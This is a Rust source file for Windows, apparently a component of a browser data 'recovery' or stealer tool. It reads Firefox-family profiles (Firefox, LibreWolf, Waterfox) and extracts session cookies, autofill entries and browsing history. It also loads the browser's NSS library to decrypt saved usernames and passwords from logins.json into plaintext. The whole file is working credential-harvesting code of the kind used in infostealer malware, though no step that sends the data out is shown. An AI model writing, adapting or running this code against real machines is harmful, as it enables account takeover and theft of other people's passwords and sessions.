use anyhow::Result;
use shared::models::recovery::{Autofill, Cookie, Credential, History};
use super::utils::{safe_cleanup_sqlite, safe_copy_sqlite};

#[cfg(windows)]
#[repr(C)]
pub struct SECItem {
    pub type_: u32,
    pub data: *mut u8,
    pub len: u32,
}

#[cfg(windows)]
pub fn extract_firefox_cookies(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<Cookie>, anyhow::Error> {
    use std::path::Path;
    let cookies_path = Path::new(profile_path).join("cookies.sqlite");
    if !cookies_path.exists() {
        return Err(anyhow::anyhow!("cookies.sqlite not found"));
    }
    let temp_db = format!(
        "{}_{}_cookies_temp.sqlite",
        std::env::temp_dir().to_string_lossy(),
        browser_name.replace(" ", "_")
    );
    safe_copy_sqlite(&cookies_path.to_string_lossy(), &temp_db)?;
    let mut cookies = Vec::new();
    {
        let conn = rusqlite::Connection::open(&temp_db)?;
        let mut stmt = conn.prepare(
            "SELECT host, name, value, path, expiry, isSecure, isHttpOnly FROM moz_cookies",
        )?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let host: String = row.get(0).unwrap_or_default();
            let name: String = row.get(1).unwrap_or_default();
            let value: String = row.get(2).unwrap_or_default();
            let path: String = row.get(3).unwrap_or_default();
            let expires_utc: i64 = row.get(4).unwrap_or_default();
            let is_secure: bool = row.get(5).unwrap_or_default();
            let is_httponly: bool = row.get(6).unwrap_or_default();
            if !host.is_empty() && !value.is_empty() {
                cookies.push(Cookie {
                    browser: browser_name.to_string(),
                    host,
                    name,
                    value,
                    path,
                    expires_utc,
                    is_secure,
                    is_httponly,
                });
            }
        }
    }
    safe_cleanup_sqlite(&temp_db);
    Ok(cookies)
}

#[cfg(windows)]
pub fn extract_firefox_autofill(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<Autofill>, anyhow::Error> {
    use std::path::Path;
    let db_path = Path::new(profile_path).join("formhistory.sqlite");
    if !db_path.exists() {
        return Err(anyhow::anyhow!("Not found"));
    }
    let temp_db = format!(
        "{}_{}_form_temp.sqlite",
        std::env::temp_dir().to_string_lossy(),
        browser_name.replace(" ", "_")
    );
    safe_copy_sqlite(&db_path.to_string_lossy(), &temp_db)?;
    let mut autofill = Vec::new();
    {
        let conn = rusqlite::Connection::open(&temp_db)?;
        let mut stmt = conn.prepare("SELECT fieldname, value FROM moz_formhistory")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let name: String = row.get(0).unwrap_or_default();
            let value: String = row.get(1).unwrap_or_default();
            if !name.is_empty() && !value.is_empty() {
                autofill.push(Autofill {
                    browser: browser_name.to_string(),
                    name,
                    value,
                });
            }
        }
    }
    safe_cleanup_sqlite(&temp_db);
    Ok(autofill)
}

#[cfg(windows)]
pub fn extract_firefox_history(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<History>, anyhow::Error> {
    use std::path::Path;
    let db_path = Path::new(profile_path).join("places.sqlite");
    if !db_path.exists() {
        return Err(anyhow::anyhow!("Not found"));
    }
    let temp_db = format!(
        "{}_{}_places_temp.sqlite",
        std::env::temp_dir().to_string_lossy(),
        browser_name.replace(" ", "_")
    );
    safe_copy_sqlite(&db_path.to_string_lossy(), &temp_db)?;
    let mut history = Vec::new();
    {
        let conn = rusqlite::Connection::open(&temp_db)?;
        let mut stmt = conn.prepare(
            "SELECT url, title, visit_count FROM moz_places ORDER BY visit_count DESC LIMIT 500",
        )?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let url: String = row.get(0).unwrap_or_default();
            let title: Option<String> = row.get(1).unwrap_or_default();
            let visits: i64 = row.get(2).unwrap_or_default();
            if !url.is_empty() {
                history.push(History {
                    browser: browser_name.to_string(),
                    url,
                    title: title.unwrap_or_default(),
                    visits,
                });
            }
        }
    }
    safe_cleanup_sqlite(&temp_db);
    Ok(history)
}

#[cfg(windows)]
pub fn decrypt_firefox_credentials(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<Credential>, anyhow::Error> {
    use base64::{Engine as _, engine::general_purpose::STANDARD};
    use libloading::{Library, Symbol};
    use serde_json::Value;
    use std::ffi::CString;
    use std::fs;
    use std::path::Path;

    let logins_path = Path::new(profile_path).join("logins.json");
    if !logins_path.exists() {
        return Err(anyhow::anyhow!("logins.json not found"));
    }

    let get_browser_dir = |browser: &str| -> Option<String> {
        use winreg::RegKey;
        use winreg::enums::*;

        let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
        let key_path = match browser {
            "Firefox" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\firefox.exe",
            "LibreWolf" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\librewolf.exe",
            "Waterfox" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\waterfox.exe",
            _ => return None,
        };

        if let Ok(key) = hklm.open_subkey(key_path) {
            if let Ok(path) = key.get_value::<String, _>("Path") {
                return Some(path);
            }
            if let Ok(default_val) = key.get_value::<String, _>("") {
                if let Some(parent) = Path::new(&default_val).parent() {
                    return Some(parent.to_string_lossy().to_string());
                }
            }
        }

        let paths = match browser {
            "Firefox" => vec![
                "C:\\Program Files\\Mozilla Firefox",
                "C:\\Program Files (x86)\\Mozilla Firefox",
            ],
            "LibreWolf" => vec![
                "C:\\Program Files\\LibreWolf",
                "C:\\Program Files (x86)\\LibreWolf",
            ],
            "Waterfox" => vec![
                "C:\\Program Files\\Waterfox",
                "C:\\Program Files (x86)\\Waterfox",
            ],
            _ => vec![],
        };

        for p in paths {
            if Path::new(p).exists() {
                return Some(p.to_string());
            }
        }
        None
    };

    let browser_dir = get_browser_dir(browser_name)
        .ok_or_else(|| anyhow::anyhow!("Browser installation directory not found"))?;

    let mozglue_path = Path::new(&browser_dir).join("mozglue.dll");
    let nss3_path = Path::new(&browser_dir).join("nss3.dll");

    let _mozglue = unsafe { Library::new(mozglue_path) };
    let lib = unsafe {
        Library::new(&nss3_path).map_err(|e| anyhow::anyhow!("Failed to load nss3.dll: {}", e))?
    };

    unsafe {
        let nss_init: Symbol<unsafe extern "C" fn(*const std::ffi::c_char) -> i32> = lib
            .get(b"NSS_Init")
            .map_err(|e| anyhow::anyhow!("NSS_Init not found: {}", e))?;

        let profile_cstr = CString::new(profile_path.to_string())?;
        if nss_init(profile_cstr.as_ptr()) != 0 {
            return Err(anyhow::anyhow!(
                "NSS_Init failed (profile might have a Master Password set)"
            ));
        }

        let pk11sdr_decrypt: Symbol<
            unsafe extern "C" fn(*mut SECItem, *mut SECItem, *mut std::ffi::c_void) -> i32,
        > = lib
            .get(b"PK11SDR_Decrypt")
            .map_err(|e| anyhow::anyhow!("PK11SDR_Decrypt not found: {}", e))?;
        let nss_shutdown: Symbol<unsafe extern "C" fn() -> i32> = lib
            .get(b"NSS_Shutdown")
            .map_err(|e| anyhow::anyhow!("NSS_Shutdown not found: {}", e))?;

        let content = fs::read_to_string(&logins_path)?;
        let json: Value = serde_json::from_str(&content)?;

        let mut creds = Vec::new();

        if let Some(logins) = json["logins"].as_array() {
            for login in logins {
                let hostname = login["hostname"].as_str().unwrap_or_default().to_string();
                let enc_username_b64 = login["encryptedUsername"].as_str().unwrap_or_default();
                let enc_password_b64 = login["encryptedPassword"].as_str().unwrap_or_default();

                if hostname.is_empty() || enc_username_b64.is_empty() || enc_password_b64.is_empty()
                {
                    continue;
                }

                if let (Ok(mut u_bytes), Ok(mut p_bytes)) = (
                    STANDARD.decode(enc_username_b64),
                    STANDARD.decode(enc_password_b64),
                ) {
                    let mut in_user = SECItem {
                        type_: 0,
                        data: u_bytes.as_mut_ptr(),
                        len: u_bytes.len() as u32,
                    };
                    let mut out_user = SECItem {
                        type_: 0,
                        data: std::ptr::null_mut(),
                        len: 0,
                    };

                    let mut in_pass = SECItem {
                        type_: 0,
                        data: p_bytes.as_mut_ptr(),
                        len: p_bytes.len() as u32,
                    };
                    let mut out_pass = SECItem {
                        type_: 0,
                        data: std::ptr::null_mut(),
                        len: 0,
                    };

                    if pk11sdr_decrypt(&mut in_user, &mut out_user, std::ptr::null_mut()) == 0 {
                        if pk11sdr_decrypt(&mut in_pass, &mut out_pass, std::ptr::null_mut()) == 0 {
                            let dec_user = String::from_utf8_lossy(std::slice::from_raw_parts(
                                out_user.data,
                                out_user.len as usize,
                            ))
                            .into_owned();
                            let dec_pass = String::from_utf8_lossy(std::slice::from_raw_parts(
                                out_pass.data,
                                out_pass.len as usize,
                            ))
                            .into_owned();

                            creds.push(Credential {
                                browser: browser_name.to_string(),
                                url: hostname,
                                username: dec_user,
                                password: dec_pass,
                            });
                        }
                    }
                }
            }
        }

        nss_shutdown();

        Ok(creds)
    }
}
